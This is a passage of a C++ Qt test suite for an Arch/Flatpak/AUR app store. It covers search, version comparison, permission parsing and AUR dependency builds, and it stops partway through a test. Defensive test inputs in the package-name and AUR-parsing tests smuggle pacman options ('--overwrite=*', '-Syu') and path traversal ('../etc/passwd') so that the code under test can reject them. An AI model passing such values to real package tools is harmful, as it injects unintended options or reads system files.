#include "aurbackend.h"
#include "catalog.h"
#include "pacmanbackend.h"
#include "store.h"
#include "storelogic.h"
#include "systemupdater.h"
#include "updatenotice.h"
#include "storesources.h"

#include <QDir>
#include <QFile>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QSignalSpy>
#include <QTemporaryDir>
#include <QTest>
#include <QTimer>
#include <QUrlQuery>

using namespace Qt::StringLiterals;

class StoreTest : public QObject
{
    Q_OBJECT

private slots:
    void preferredSource();
    void categories();
    void kindWords();
    void ids();
    void packageNames();
    void wishes();
    void paragraphs();
    void permissions_data();
    void permissions();
    void pacmanProgress();
    void pacmanFailures();
    void search();
    void sizes();
    void aurPackages();
    void versions_data();
    void versions();
    void packageFiles();
    void makepkgFailures();

    void catalogAliases();
    void storeFromArch();
    void storeFailure();
    void aurBuilds();
    void aurBuildFails();
    void storeWithAur();
    void lineDiffs();
    void changedRecipeIsRead();
    void updateOutput();
    void updateConflict();
    void updateGroups();
    void updateNotices();
    void systemUpdates();
    void systemUpdateStops();
    void systemUpdateFails();

private:
    // Un faux AUR : les paquets qu'il connaît, et ceux qui en fournissent d'autres
    QHash<QString, QJsonObject> m_aur;
    QHash<QString, QString> m_provides;
    QStringList m_fetched;

    static QJsonObject aurPackage(const QString &name, const QStringList &depends = {}, double popularity = 1)
    {
        return {{u"Name"_s, name}, {u"PackageBase"_s, name}, {u"Version"_s, u"1.0-1"_s},
                {u"Description"_s, u"Le paquet "_s + name}, {u"Maintainer"_s, u"quelqu'un"_s},
                {u"NumVotes"_s, 12}, {u"Popularity"_s, popularity}, {u"OutOfDate"_s, QJsonValue()},
                {u"Depends"_s, QJsonArray::fromStringList(depends)}, {u"License"_s, QJsonArray{u"MIT"_s}}};
    }

    static QByteArray results(const QList<QJsonObject> &packages)
    {
        QJsonArray array;
        for (const QJsonObject &p : packages)
            array.append(p);
        return QJsonDocument(QJsonObject{{u"resultcount"_s, int(array.size())}, {u"results"_s, array},
                                         {u"type"_s, u"multiinfo"_s}, {u"version"_s, 5}}).toJson();
    }

    AurBackend::Fetch fakeFetch()
    {
        return [this](const QUrl &url, std::function<void(bool, const QByteArray &)> done) {
            m_fetched.append(url.path());
            const QString path = url.path();
            QByteArray data;
            if (path == "/rpc/v5/info"_L1) {
                QList<QJsonObject> found;
                for (const QString &name : QUrlQuery(url).allQueryItemValues(u"arg[]"_s)) {
                    if (m_aur.contains(name))
                        found.append(m_aur.value(name));
                }
                data = results(found);
            } else if (path.startsWith("/rpc/v5/search/"_L1)) {
                const QString text = path.section(u'/', -1);
                QList<QJsonObject> found;
                if (QUrlQuery(url).queryItemValue(u"by"_s) == "provides"_L1) {
                    if (m_provides.contains(text))
                        found.append(m_aur.value(m_provides.value(text)));
                } else {
                    for (const QJsonObject &p : std::as_const(m_aur)) {
                        if (p.value("Name"_L1).toString().contains(text))
                            found.append(p);
                    }
                }
                data = results(found);
            } else if (path.endsWith(".tar.gz"_L1)) {
                // Le faux tar n'y lit que le nom du paquet de base
                data = path.section(u'/', -1).chopped(7).toUtf8();
            } else if (path.endsWith("/PKGBUILD"_L1)) {
                data = "pkgname=" + QUrlQuery(url).queryItemValue(u"h"_s).toUtf8() + '\n';
            }
            QTimer::singleShot(0, this, [done, data] { done(true, data); });
        };
    }

    static void fakeSystem(const QTemporaryDir &dir, const QByteArray &installed)
    {
        qputenv("STORE_FAKE_DIR", dir.path().toUtf8());
        QFile file(dir.filePath(u"installed"_s));
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write(installed);
    }

    static QStringList log(const QTemporaryDir &dir)
    {
        QFile file(dir.filePath(u"log"_s));
        if (!file.open(QIODevice::ReadOnly))
            return {};
        return QString::fromUtf8(file.readAll()).split(u'\n', Qt::SkipEmptyParts);
    }

    static StoreApp app(const QString &id, const QString &name, const QStringList &categories,
                        const QString &package = {}, const QString &ref = {})
    {
        StoreApp a;
        a.id = id;
        a.name = name;
        a.categories = categories;
        a.archPackage = package;
        a.flatpakRef = ref;
        a.summary = u"résumé de "_s + name;
        return a;
    }
};

void StoreTest::preferredSource()
{
    using StoreSources::preferredSource;
    // Sur les deux : Flathub seulement si l'éditeur y est vérifié
    QCOMPARE(preferredSource(true, true, true, false), u"flathub"_s);
    QCOMPARE(preferredSource(true, false, true, false), u"arch"_s);
    // Ce qui touche au système : Arch, même vérifié
    QCOMPARE(preferredSource(true, true, true, true), u"arch"_s);
    // Une seule source : celle-là, ou aucune
    QCOMPARE(preferredSource(true, false, false, true), u"flathub"_s);
    QCOMPARE(preferredSource(false, false, true, false), u"arch"_s);
    QCOMPARE(preferredSource(false, false, false, false), QString());
}

void StoreTest::categories()
{
    QCOMPARE(StoreLogic::categories().first(), u"all"_s);
    QCOMPARE(StoreLogic::categoryOf({u"Network"_s, u"WebBrowser"_s}), u"internet"_s);
    QCOMPARE(StoreLogic::categoryOf({u"Graphics"_s, u"RasterGraphics"_s}), u"creation"_s);
    // Un jeu reste un jeu, même rangé aussi en « Graphics »
    QCOMPARE(StoreLogic::categoryOf({u"Graphics"_s, u"Game"_s}), u"games"_s);
    QCOMPARE(StoreLogic::categoryOf({u"Utility"_s}), u"tools"_s);
    QCOMPARE(StoreLogic::categoryOf({}), u"tools"_s);
    QCOMPARE(StoreLogic::categoryLabel(u"media"_s), u"son et vidéo"_s);
}

void StoreTest::kindWords()
{
    QCOMPARE(StoreLogic::kindWord({u"Network"_s, u"WebBrowser"_s}), u"navigateur"_s);
    QCOMPARE(StoreLogic::kindWord({u"Graphics"_s, u"2DGraphics"_s, u"RasterGraphics"_s}), u"dessin"_s);
    QCOMPARE(StoreLogic::kindWord({u"Utility"_s}), QString());
}

void StoreTest::ids()
{
    QCOMPARE(StoreLogic::normalizedId(u"com.valvesoftware.Steam.desktop"_s), u"com.valvesoftware.Steam"_s);
    QCOMPARE(StoreLogic::normalizedId(u"org.kde.krita"_s), u"org.kde.krita"_s);
}

void StoreTest::packageNames()
{
    QVERIFY(StoreLogic::validPackageName(u"firefox"_s));
    QVERIFY(StoreLogic::validPackageName(u"lib32-mesa"_s));
    QVERIFY(StoreLogic::validPackageName(u"gtk+3"_s));
    QVERIFY(StoreLogic::validPackageName(u"python-pyqt6"_s));
    // Jamais une option, un chemin ou un motif
    QVERIFY(!StoreLogic::validPackageName(u"-Syu"_s));
    QVERIFY(!StoreLogic::validPackageName(u"--overwrite=*"_s));
    QVERIFY(!StoreLogic::validPackageName(u"../etc/passwd"_s));
    QVERIFY(!StoreLogic::validPackageName(u"a b"_s));
    QVERIFY(!StoreLogic::validPackageName(u""_s));
    QVERIFY(!StoreLogic::validPackageName(u".hidden"_s));
}

void StoreTest::wishes()
{
    QCOMPARE(StoreLogic::wishCategories(u"navigateur"_s), QStringList{u"WebBrowser"_s});
    QCOMPARE(StoreLogic::wishCategories(u"Dessiner"_s).first(), u"RasterGraphics"_s);
    QCOMPARE(StoreLogic::wishCategories(u"jouer"_s), QStringList{u"Game"_s});
    QCOMPARE(StoreLogic::wishCategories(u"browser"_s), QStringList{u"WebBrowser"_s});
    QVERIFY(StoreLogic::wishCategories(u"firefox"_s).isEmpty());
    // Avec les articles et les tournures de la ligne
    QCOMPARE(StoreLogic::wishCategories(u"un navigateur"_s), QStringList{u"WebBrowser"_s});
    QCOMPARE(StoreLogic::wishCategories(u"de quoi jouer"_s), QStringList{u"Game"_s});
    QCOMPARE(StoreLogic::wishCategories(u"un logiciel pour dessiner"_s).first(), u"RasterGraphics"_s);
    QCOMPARE(StoreLogic::wishCategories(u"an app to draw"_s).first(), u"RasterGraphics"_s);
    QCOMPARE(StoreLogic::bareQuery(u"le navigateur"_s), u"navigateur"_s);
    QCOMPARE(StoreLogic::bareQuery(u"Firefox"_s), u"firefox"_s);
    QCOMPARE(StoreLogic::bareQuery(u"l’Éditeur"_s), u"editeur"_s);
}

void StoreTest::paragraphs()
{
    const QStringList text = StoreLogic::paragraphs(
        u"<p>Un atelier de <em>peinture</em>.</p><ul><li>Pinceaux</li><li>Calques</li></ul><p>Libre.</p>"_s);
    QCOMPARE(text, (QStringList{u"Un atelier de peinture."_s, u"· Pinceaux"_s, u"· Calques"_s, u"Libre."_s}));
    QVERIFY(StoreLogic::paragraphs(QString()).isEmpty());
}

void StoreTest::permissions_data()
{
    QTest::addColumn<QByteArray>("metadata");
    QTest::addColumn<QString>("files");
    QTest::addColumn<bool>("network");
    QTest::addColumn<bool>("wide");

    QTest::newRow("navigateur")
        << QByteArray("[Application]\nname=org.mozilla.firefox\n\n[Context]\nshared=network;ipc;\n"
                      "sockets=wayland;pulseaudio;\nfilesystems=xdg-download;\n")
        << u"Téléchargements seulement"_s << true << false;
    QTest::newRow("dessin")
        << QByteArray("[Context]\nsockets=wayland;\nfilesystems=xdg-pictures:ro;xdg-documents;\n")
        << u"Images, Documents"_s << false << false;
    QTest::newRow("tout")
        << QByteArray("[Context]\nshared=network;\nfilesystems=host;\n")
        << u"tous"_s << true << true;
    QTest::newRow("rien")
        << QByteArray("[Context]\nsockets=wayland;\n")
        << u"seulement ceux que tu lui donnes"_s << false << false;
}

void StoreTest::permissions()
{
    QFETCH(QByteArray, metadata);
    QFETCH(QString, files);
    QFETCH(bool, network);
    QFETCH(bool, wide);

    const auto list = StoreLogic::flatpakPermissions(metadata);
    QVERIFY(list.size() >= 2);
    QCOMPARE(list.at(0).what, u"tes fichiers"_s);
    QCOMPARE(list.at(0).reach, files);
    QCOMPARE(list.at(0).wide, wide);
    QCOMPARE(list.at(1).what, u"le réseau"_s);
    QCOMPARE(list.at(1).none, !network);

    QVERIFY(StoreLogic::flatpakPermissions({}).isEmpty());
    // Qui peut parler à Flatpak sort de son bac à sable
    const auto escape = StoreLogic::flatpakPermissions("[Context]\n[Session Bus Policy]\norg.freedesktop.Flatpak=talk\n");
    QVERIFY(std::any_of(escape.cbegin(), escape.cend(), [](const auto &p) { return p.wide && p.what == u"son bac à sable"_s; }));
}

void StoreTest::pacmanProgress()
{
    StoreLogic::PacmanProgress p;
    QCOMPARE(p.fraction(), -1.0);
    QVERIFY(!p.read(u"resolving dependencies..."_s));
    QVERIFY(p.read(u"Packages (4) a-1  b-1  c-1  krita-5"_s));
    QCOMPARE(p.total, 4);
    QCOMPARE(p.fraction(), 0.0);
    QVERIFY(p.read(u" downloading a..."_s));
    QVERIFY(p.read(u" downloading b..."_s));
    QCOMPARE(p.fraction(), 2 / 8.0);
    QVERIFY(p.read(u"( 1/4) installing a"_s));
    QCOMPARE(p.fraction(), 5 / 8.0);
    QVERIFY(p.read(u"(4/4) installing krita"_s));
    QCOMPARE(p.fraction(), 1.0);
    QVERIFY(p.read(u"error: failed to commit transaction (conflicting files)"_s));
    QCOMPARE(p.error, u"failed to commit transaction (conflicting files)"_s);
}

void StoreTest::pacmanFailures()
{
    QVERIFY(StoreLogic::pacmanFailure(126, {}).contains(u"mot de passe"_s));
    QVERIFY(StoreLogic::pacmanFailure(1, u"failed to init transaction (unable to lock database)"_s).contains(u"autre installation"_s));
    QVERIFY(StoreLogic::pacmanFailure(1, u"target not found: foo"_s).contains(u"à jour"_s));
    QVERIFY(StoreLogic::pacmanFailure(1, u"failed to prepare transaction (could not satisfy dependencies)"_s).contains(u"besoin"_s));
    QVERIFY(StoreLogic::pacmanFailure(1, u"something odd"_s).contains(u"something odd"_s));
}

void StoreTest::search()
{
    using StoreLogic::searchScore;
    QCOMPARE(searchScore(u"firefox"_s, u"Firefox"_s, {}), 100);
    QVERIFY(searchScore(u"fire"_s, u"Firefox"_s, {}) > searchScore(u"fox"_s, u"Firefox"_s, {}));
    QVERIFY(searchScore(u"studio"_s, u"OBS Studio"_s, {}) > 0);
    QVERIFY(searchScore(u"eleve"_s, u"Élève"_s, {}) > 0);
    QCOMPARE(searchScore(u"peinture"_s, u"Krita"_s, u"peinture numérique"_s), 20);
    QCOMPARE(searchScore(u"zz"_s, u"Krita"_s, u"peinture"_s), 0);
    // Rien de cherché : tout passe
    QCOMPARE(searchScore(QString(), u"Krita"_s, {}), 1);
}

void StoreTest::sizes()
{
    QCOMPARE(StoreLogic::pacmanSize(u"260.50 MiB"_s), qint64(260.5 * 1024 * 1024));
    QCOMPARE(StoreLogic::pacmanSize(u"1.00 GiB"_s), qint64(1024LL * 1024 * 1024));
    QCOMPARE(StoreLogic::pacmanSize(u"nothing"_s), qint64(0));
    QVERIFY(StoreLogic::sizeText(0).isEmpty());
    QVERIFY(!StoreLogic::sizeText(98'000'000).isEmpty());
}

void StoreTest::aurPackages()
{
    const QByteArray json = R"({"resultcount":1,"results":[{"Name":"ventoy-bin","PackageBase":"ventoy-bin",
        "Version":"1.1.19-2","Description":"A new bootable USB solution","Maintainer":null,"NumVotes":467,
        "Popularity":5.19,"OutOfDate":1700000000,"Depends":["bash","xz>=5"],"Provides":["ventoy"],
        "License":["GPL-3.0-or-later"]},{"Name":"--evil","PackageBase":"x"}],"type":"multiinfo","version":5})";
    const auto packages = StoreLogic::aurPackages(json);
    // Un nom qui serait une option ne passe pas
    QCOMPARE(packages.size(), 1);
    const auto &p = packages.first();
    QCOMPARE(p.name, u"ventoy-bin"_s);
    QCOMPARE(p.version, u"1.1.19-2"_s);
    QCOMPARE(p.depends, (QStringList{u"bash"_s, u"xz>=5"_s}));
    QCOMPARE(p.provides, QStringList{u"ventoy"_s});
    QVERIFY(p.maintainer.isEmpty());
    QVERIFY(p.outOfDate);
    QCOMPARE(p.votes, 467);

    QString error;
    QVERIFY(StoreLogic::aurPackages("<html>", &error).isEmpty());
    QVERIFY(!error.isEmpty());
    QVERIFY(StoreLogic::aurPackages(R"({"type":"error","error":"Too many package results.","results":[]})", &error).isEmpty());
    QCOMPARE(error, u"Too many package results."_s);

    QVERIFY(StoreLogic::sameFamily(u"ventoy"_s, u"ventoy-bin"_s));
    QVERIFY(StoreLogic::sameFamily(u"Ventoy"_s, u"ventoy"_s));
    QVERIFY(!StoreLogic::sameFamily(u"ventoy"_s, u"iventoy-bin"_s));
    QVERIFY(!StoreLogic::sameFamily(u"ventoy"_s, u"ventoyisomanager-bin"_s));
    QCOMPARE(StoreLogic::dependencyName(u"java-runtime>=11"_s), u"java-runtime"_s);
    QCOMPARE(StoreLogic::dependencyName(u"python: for scripts"_s), u"python"_s);
    QCOMPARE(StoreLogic::dependencyName(u"glibc"_s), u"glibc"_s);
}

void StoreTest::versions_data()
{
    QTest::addColumn<QString>("a");
    QTest::addColumn<QString>("b");
    QTest::addColumn<int>("expected");
    // Les réponses de vercmp (pacman 7)
    const std::tuple<const char *, const char *, int> pairs[] = {
        {"1.0", "1.0", 0}, {"1.0", "1.1", -1}, {"1.1", "1.0", 1}, {"1.0.1", "1.0", 1},
        {"1.0a", "1.0", -1}, {"1.0", "1.0a", 1}, {"1:1.0", "2.0", 1}, {"1.0-2", "1.0-10", -1},
        {"1.0-1", "1.0", 0}, {"2.0rc1", "2.0", -1}, {"1.0.0", "1.0", 1}, {"1.0_1", "1.0.1", 0},
        {"r123.abc", "r99.def", 1}, {"1.1.19-2", "1.1.19-1", 1}, {"0.9", "0.10", -1}, {"1..0", "1.0", 1},
        {"1.0", "1.0.a", -1}, {"20240101", "1.0", 1}, {"1.0+2", "1.0.2", 0}, {"a", "b", -1},
    };
    for (const auto &[a, b, expected] : pairs)
        QTest::addRow("%s vs %s", a, b) << QString::fromLatin1(a) << QString::fromLatin1(b) << expected;
}

void StoreTest::versions()
{
    QFETCH(QString, a);
    QFETCH(QString, b);
    QFETCH(int, expected);
    QCOMPARE(StoreLogic::vercmp(a, b), expected);
}

void StoreTest::packageFiles()
{
    using StoreLogic::packageOfFile;
    QCOMPARE(packageOfFile(u"/home/x/.cache/nashi-store/aur/ventoy-bin/ventoy-bin-1.1.19-2-x86_64.pkg.tar.zst"_s), u"ventoy-bin"_s);
    QCOMPARE(packageOfFile(u"yay-12.4.2-1-x86_64.pkg.tar.zst"_s), u"yay"_s);
    QCOMPARE(packageOfFile(u"font-x-1:2.0-3-any.pkg.tar.xz"_s), u"font-x"_s);
    QCOMPARE(packageOfFile(u"ventoy-bin-debug-1.0-1-x86_64.pkg.tar.zst"_s), u"ventoy-bin-debug"_s);
    QVERIFY(packageOfFile(u"/etc/passwd"_s).isEmpty());
    QVERIFY(packageOfFile(u"ventoy.tar.gz"_s).isEmpty());
    QVERIFY(packageOfFile(u"--config-1-1-x86_64.pkg.tar.zst"_s).isEmpty());
}

void StoreTest::makepkgFailures()
{
    using StoreLogic::makepkgFailure;
    QVERIFY(makepkgFailure(1, u"==> ERROR: One or more PGP signatures could not be verified!"_s).contains(u"clé"_s));
    QVERIFY(makepkgFailure(1, u"==> ERROR: One or more files did not pass the validity check!"_s).contains(u"recette"_s));
    QVERIFY(makepkgFailure(4, u"==> ERROR: A failure occurred in build()."_s).contains(u"construction"_s));
    QVERIFY(makepkgFailure(127, {}).contains(u"makepkg"_s));
    QVERIFY(!makepkgFailure(1, {}).isEmpty());
}

void StoreTest::catalogAliases()
{
    StoreCatalog catalog;
    StoreApp retro = app(u"com.libretro.RetroArch"_s, u"RetroArch"_s, {u"Game"_s}, u"retroarch"_s);
    retro.aliases = {u"org.libretro.RetroArch"_s};
    catalog.setApps({retro});
    QVERIFY(catalog.app(u"org.libretro.RetroArch"_s));
    QVERIFY(catalog.app(u"ORG.LIBRETRO.RETROARCH"_s));
    QCOMPARE(catalog.byArchPackage(u"retroarch"_s)->id, u"com.libretro.RetroArch"_s);
    // Un paquet disparu des dépôts : l'app sans autre source disparaît
    catalog.keepArchPackages({});
    QVERIFY(!catalog.app(u"com.libretro.RetroArch"_s));
}

void StoreTest::storeFromArch()
{
    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    qputenv("STORE_FAKE_DIR", dir.path().toUtf8());
    QFile installed(dir.filePath(u"installed"_s));
    QVERIFY(installed.open(QIODevice::WriteOnly));
    installed.write("vlc\n");
    installed.close();

    StoreCatalog catalog;
    PacmanBackend pacman;
    pacman.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), {QStringLiteral(NASHI_STORE_FAKE "/helper")}, {});
    Store store(&catalog, nullptr, &pacman);
    QSignalSpy changed(&store, &Store::changed);
    pacman.refresh();
    QVERIFY(changed.wait());
    catalog.setApps({
        app(u"org.videolan.VLC"_s, u"VLC"_s, {u"AudioVideo"_s, u"Video"_s, u"Player"_s}, u"vlc"_s),
        app(u"org.kde.krita"_s, u"Krita"_s, {u"Graphics"_s, u"RasterGraphics"_s}, u"krita"_s),
        // Plus dans les dépôts : n'apparaît pas
        app(u"org.example.Ghost"_s, u"Ghost"_s, {u"Utility"_s}, u"ghost"_s),
    });
    QTRY_VERIFY(store.ready());

    QCOMPARE(store.installedCount(), 1);
    // Ghost part quand pacman -Si a dit qu'il n'est plus dans les dépôts
    QTRY_COMPARE(store.discover(u"all"_s, {}).size(), 2);
    QCOMPARE(store.discover(u"creation"_s, {}).size(), 1);
    QCOMPARE(store.discover(u"all"_s, u"dessiner"_s).first().toMap().value(u"name"_s), u"Krita"_s);

    const QVariantMap krita = store.details(u"org.kde.krita"_s);
    QCOMPARE(krita.value(u"source"_s), u"arch"_s);
    QCOMPARE(krita.value(u"version"_s), u"1.0-1"_s);
    QCOMPARE(krita.value(u"installed"_s).toBool(), false);
    QCOMPARE(krita.value(u"kind"_s), u"dessin"_s);
    QCOMPARE(krita.value(u"permissions"_s).toList().size(), 1);
    // Une seule source ici : rien à choisir, mais elle dit que ce n'est pas l'AUR
    QCOMPARE(krita.value(u"choice"_s).toBool(), false);
    QCOMPARE(krita.value(u"sources"_s).toList().size(), 1);
    QVERIFY(krita.value(u"sources"_s).toList().first().toMap().value(u"about"_s).toString().contains(u"AUR"_s));

    const QVariantList found = store.find(u"krita"_s);
    QVERIFY(found.first().toMap().value(u"exact"_s).toBool());

    // Installer : en cours, une jauge, puis installé
    QSignalSpy done(&store, &Store::done);
    QVERIFY(store.install(u"org.kde.krita"_s));
    QVERIFY(store.details(u"org.kde.krita"_s).value(u"busy"_s).toBool());
    // Pas deux fois la même opération
    QVERIFY(!store.install(u"org.kde.krita"_s));
    QVERIFY(done.wait());
    QCOMPARE(done.first().at(0), u"org.kde.krita"_s);
    QCOMPARE(done.first().at(1), u"install"_s);
    QCOMPARE(done.first().at(2).toBool(), true);
    QCOMPARE(store.installedCount(), 2);
    QVERIFY(!store.details(u"org.kde.krita"_s).value(u"busy"_s).toBool());

    // Puis le retirer
    done.clear();
    QVERIFY(store.remove(u"org.kde.krita"_s));
    QVERIFY(done.wait());
    QCOMPARE(done.first().at(2).toBool(), true);
    QCOMPARE(store.installedCount(), 1);
    // Ce qui n'est pas là ne se retire pas
    QVERIFY(!store.remove(u"org.kde.krita"_s));
}

void StoreTest::storeFailure()
{
    QTemporaryDir dir;
    qputenv("STORE_FAKE_DIR", dir.path().toUtf8());
    QFile installed(dir.filePath(u"installed"_s));
    QVERIFY(installed.open(QIODevice::WriteOnly));
    installed.close();

    StoreCatalog catalog;
    PacmanBackend pacman;
    pacman.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), {QStringLiteral(NASHI_STORE_FAKE "/helper")}, {});
    Store store(&catalog, nullptr, &pacman);
    pacman.refresh();
    catalog.setApps({app(u"org.example.Broken"_s, u"Broken"_s, {u"Utility"_s}, u"broken"_s)});
    QTRY_VERIFY(store.ready());

    QSignalSpy done(&store, &Store::done);
    QVERIFY(store.install(u"org.example.Broken"_s));
    QVERIFY(done.wait());
    QCOMPARE(done.first().at(2).toBool(), false);
    QVERIFY(done.first().at(3).toString().contains(u"conflit"_s));
    QCOMPARE(store.installedCount(), 0);
}

void StoreTest::aurBuilds()
{
    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    fakeSystem(dir, "base-devel\n");
    // demo-bin : libdep (dépôts), aurdep (l'AUR, avec sa propre dépendance
    // de l'AUR), un paquet virtuel fourni par provider-pkg
    m_aur = {
        {u"demo-bin"_s, aurPackage(u"demo-bin"_s, {u"libdep"_s, u"aurdep>=1"_s, u"virtual-thing"_s})},
        {u"aurdep"_s, aurPackage(u"aurdep"_s, {u"deeper"_s})},
        {u"deeper"_s, aurPackage(u"deeper"_s)},
        {u"provider-pkg"_s, aurPackage(u"provider-pkg"_s)},
    };
    m_provides = {{u"virtual-thing"_s, u"provider-pkg"_s}};

    PacmanBackend pacman;
    pacman.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), {QStringLiteral(NASHI_STORE_FAKE "/helper")}, {});
    AurBackend aur(&pacman);
    aur.setFetch(fakeFetch());
    aur.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), QStringLiteral(NASHI_STORE_FAKE "/makepkg"),
                    QStringLiteral(NASHI_STORE_FAKE "/tar"));
    aur.setBuildFolder(dir.filePath(u"aur"_s));
    aur.setRecipeFolder(dir.filePath(u"recipes"_s));
    QVERIFY(aur.available());

    QSignalSpy finished(&aur, &AurBackend::finished);
    QSignalSpy progress(&aur, &AurBackend::progress);
    // Ce que demo-bin fait venir de l'AUR n'a jamais été montré : l'installation
    // s'arrête, sans rien toucher, sur ces recettes-là, pas sur la sienne
    QStringList toRead;
    QList<std::pair<QString, QByteArray>> read;
    connect(&aur, &AurBackend::recipeChanged, this, [&](int, const QList<RecipeChange> &changes) {
        for (const RecipeChange &change : changes) {
            toRead.append(change.base);
            read.append({change.base, change.fingerprint});
        }
    });
    aur.run(u"install"_s, u"demo-bin"_s);
    QVERIFY(finished.wait(10000));
    QVERIFY(!finished.first().at(1).toBool());
    toRead.sort();
    QCOMPARE(toRead, (QStringList{u"aurdep"_s, u"deeper"_s, u"provider-pkg"_s}));
    QCOMPARE(log(dir), QStringList());
    for (const auto &[base, fingerprint] : std::as_const(read))
        aur.approve(base, fingerprint);

    finished.clear();
    progress.clear();
    const int operation = aur.run(u"install"_s, u"demo-bin"_s);
    QVERIFY(finished.wait(10000));
    QCOMPARE(finished.first().at(0).toInt(), operation);
    QCOMPARE(finished.first().at(2).toString(), QString());
    QVERIFY(finished.first().at(1).toBool());

    // Les dépôts d'abord, puis chaque paquet après ses dépendances, et ce
    // qui a été demandé installé tel quel, le reste comme dépendances
    const QStringList steps = log(dir);
    QCOMPARE(steps.first(), u"deps libdep"_s);
    const auto before = [&steps](const QString &first, const QString &then) {
        return steps.contains(first) && steps.contains(then) && steps.indexOf(first) < steps.indexOf(then);
    };
    QVERIFY(before(u"build deeper"_s, u"build aurdep"_s));
    QVERIFY(before(u"build aurdep"_s, u"build demo-bin"_s));
    // virtual-thing : le paquet de l'AUR qui le fournit
    QVERIFY(before(u"build provider-pkg"_s, u"build demo-bin"_s));
    QCOMPARE(steps.last(), u"local aur/demo-bin/demo-bin-1.0-1-x86_64.pkg.tar.zst"_s);
    QVERIFY(steps.contains(u"local-deps aur/aurdep/aurdep-1.0-1-x86_64.pkg.tar.zst"_s));
    // Le paquet -debug n'est pas installé
    QVERIFY(!steps.join(u' ').contains(u"debug"_s));
    QCOMPARE(steps.size(), 9);
    // La jauge avance jusqu'au bout
    QCOMPARE(progress.last().at(1).toDouble(), 1.0);

    // Une dépendance que personne ne fournit
    m_aur.insert(u"lonely"_s, aurPackage(u"lonely"_s, {u"nowhere"_s}));
    finished.clear();
    aur.run(u"install"_s, u"lonely"_s);
    QVERIFY(finished.wait(10000));
    QVERIFY(!finished.first().at(1).toBool());
    QVERIFY(finished.first().at(2).toString().contains(u"nowhere"_s));

    // Pas dans l'AUR
    finished.clear();
    aur.run(u"install"_s, u"ghost"_s);
    QVERIFY(finished.wait(10000));
    QVERIFY(finished.first().at(2).toString().contains(u"ghost"_s));
}

void StoreTest::aurBuildFails()
{
    QTemporaryDir dir;
    fakeSystem(dir, "base-devel\n");
    m_aur = {{u"broken-build"_s, aurPackage(u"broken-build"_s)}};
    PacmanBackend pacman;
    pacman.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), {QStringLiteral(NASHI_STORE_FAKE "/helper")}, {});
    AurBackend aur(&pacman);
    aur.setFetch(fakeFetch());
    aur.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), QStringLiteral(NASHI_STORE_FAKE "/makepkg"),
                    QStringLiteral(NASHI_STORE_FAKE "/tar"));
    aur.setBuildFolder(dir.filePath(u"aur"_s));
    aur.setRecipeFolder(dir.filePath(u"recipes"_s));

    QSignalSpy finished(&aur, &AurBackend::finished);
    aur.run(u"install"_s, u"broken-build"_s);
    QVERIFY(finished.wait(10000));
    QVERIFY(!finished.first().at(1).toBool());
    QVERIFY(finished.first().at(2).toString().contains(u"construction"_s));
    // Rien d'installé
    QCOMPARE(log(dir), QStringList{u"build broken-build"_s});
}

void StoreTest::storeWithAur()
{
    QTemporaryDir dir;
    fakeSystem(dir, "base-devel\nold-tool\n");
    {
        // old-tool vient de l'AUR, en 0.9 ; l'AUR a la 1.0
        QFile foreign(dir.filePath(u"foreign"_s));
        QVERIFY(foreign.open(QIODevice::WriteOnly));
        foreign.write("old-tool 0.9-1\nhomemade 1-1\n");
    }
    m_aur = {
        {u"ventoy"_s, aurPackage(u"ventoy"_s, {}, 0.6)},
        {u"ventoy-bin"_s, aurPackage(u"ventoy-bin"_s, {}, 5.2)},
        {u"iventoy-bin"_s, aurPackage(u"iventoy-bin"_s, {}, 0.1)},
        {u"old-tool"_s, aurPackage(u"old-tool"_s)},
    };

    StoreCatalog catalog;
    PacmanBackend pacman;
    pacman.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), {QStringLiteral(NASHI_STORE_FAKE "/helper")}, {});
    AurBackend aur(&pacman);
    aur.setFetch(fakeFetch());
    aur.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), QStringLiteral(NASHI_STORE_FAKE "/makepkg"),
                    QStringLiteral(NASHI_STORE_FAKE "/tar"));
    aur.setBuildFolder(dir.filePath(u"aur"_s));
    aur.setRecipeFolder(dir.filePath(u"recipes"_s));
    Store store(&catalog, nullptr, &pacman);
    store.setAur(&aur);
    pacman.refresh();
    catalog.setApps({app(u"org.videolan.VLC"_s, u"VLC"_s, {u"AudioVideo"_s}, u"vlc"_s)});
    QTRY_VERIFY(store.ready());

    // Ce qui est installé depuis l'AUR est là, avec sa mise à jour ; un
    // paquet fait à la main (inconnu de l'AUR) n'y est pas
    QTRY_COMPARE(store.installedCount(), 1);
    QCOMPARE(store.installedApps().first().toMap().value(u"id"_s), u"aur:old-tool"_s);
    QCOMPARE(store.updateCount(), 1);
    QCOMPARE(store.updatableApps().size(), 1);

    // Chercher : le catalogue d'abord, puis l'AUR, variantes du nom en tête
    QVERIFY(!store.aurSearched(u"ventoy"_s));
    QSignalSpy searched(&store, &Store::aurSearchDone);
    store.searchAur(u"ventoy"_s);
    QVERIFY(searched.wait());
    const QVariantList rows = store.discover(u"all"_s, u"ventoy"_s);
    QCOMPARE(rows.size(), 3);
    QCOMPARE(rows.at(0).toMap().value(u"name"_s), u"ventoy-bin"_s);
    QCOMPARE(rows.at(1).toMap().value(u"name"_s), u"ventoy"_s);
    QCOMPARE(rows.at(2).toMap().value(u"name"_s), u"iventoy-bin"_s);
    QVERIFY(rows.at(0).toMap().value(u"aur"_s).toBool());
    QCOMPARE(rows.at(0).toMap().value(u"sourceLabel"_s), u"AUR"_s);

    // Pour la ligne : deux variantes, aucune n'est « exacte »
    const QVariantList line = store.findAur(u"ventoy"_s);
    QCOMPARE(line.size(), 2);
    QVERIFY(!line.at(0).toMap().value(u"exact"_s).toBool());

    // La fiche avertit, et lit la recette sur demande
    QVariantMap sheet = store.details(u"aur:ventoy-bin"_s);
    QVERIFY(sheet.value(u"warning"_s).toString().contains(u"AUR"_s));
    QVERIFY(!sheet.value(u"recipeRead"_s).toBool());
